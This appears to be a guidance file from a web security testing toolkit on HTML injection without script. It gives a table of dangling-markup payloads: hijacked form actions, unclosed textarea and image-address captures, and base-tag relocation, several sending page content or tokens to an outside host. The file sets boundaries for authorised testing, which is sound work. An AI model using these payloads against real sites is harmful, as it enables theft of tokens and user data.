---
name: html-injection-dangling-markup
description: Load when tags are accepted in a page but script is stripped or blocked by policy. Uses forms, base, meta and unclosed attributes to show what plain markup can still achieve.
pack: client
mode: guided
when: has:html+header:content-security-policy+has:params, has:html+param:*message*, has:html+param:*error*
cwe: CWE-80, CWE-79
checks: xss.reflected
ops: analyzers.csp, analyzers.form_action_review, analyzers.html_forms_extract
---
# HTML Injection Without Script

## Purpose
Give an injection that cannot run script its proper value. Markup alone can capture what follows it in the page, redirect a form, move relative addresses or weaken the referrer policy. Try these before filing a low "content injection".

## Boundaries
- Forms in a proof collect nothing: the operator types dummy text, and the receiving page on their host shows only that a field arrived.
- Use your own link and session. A fake login form is described, never shown to anybody.

## Workflow
1. Confirm which tags and attributes survive. Send `<b>`, `<a href>`, `<img src>`, `<form action>`, `<base href>`, `<meta>`, `<style>`, `<button formaction>` one by one and read the returned markup.
2. Save the page and mark what stands after the injection point: a token, a form, scripts with relative addresses, personal data. Position decides which technique fits.
3. Read `form-action`, `base-uri`, `img-src` and `style-src` from the CSP with `toolkit_run("analyzers.csp")`. Remember that the first two do not inherit from `default-src`.
4. Choose from the table, test in the operator's browser, and keep the simplest variant.

## Techniques
| Surviving markup | Effect | Limits |
|---|---|---|
| `<form action=//own.example>` before an existing form | the parser ignores the inner form tag, so its fields and token go to your host on submit | `form-action`; needs a click |
| `<button form=ID formaction=...>` | joins a form elsewhere in the page by its id | `form-action` |
| `<form action=...><textarea name=x>` never closed | everything after it becomes the field's text | needs a submit, visible page damage |
| `<img src='//own.example/?` with an open quote | the following markup up to the next quote is sent as an address | Chromium refuses addresses that contain both a line break and `<`; `img-src` |
| `<base href=//own.example/>` | later relative scripts, links and forms point to your host | `base-uri`; must precede them |
| `<meta http-equiv=refresh content="0;url=...">` | moves the visitor away without a click | an open redirect in value |
| `<meta name=referrer content=unsafe-url>` or `referrerpolicy` on an image | full address sent to your host | pays if the address holds a token |
| `<style>` | see `css-injection-data-leak` | `style-src` |
| `id`, `name` | see `dom-clobbering` | needs reading code |

A `<base>` that relocates a relative script is script execution after all; report it as XSS.

## Evidence to keep
- The page source around the injection, and the tree the browser built.
- The request at the operator's host with the token masked.
- The policy and the reason why script did not run.

## When to stop
If only inline formatting tags survive, or nothing valuable follows the injection, state it as text and formatting injection and check the program's stance before submitting.

## Common mistakes
- Testing where the injection comes last in the document, then declaring that nothing can be captured.
- Forgetting `<title>` or `<textarea>` around the echo, which turns all tags into text.
- Reporting link injection in a page that labels user content as such.
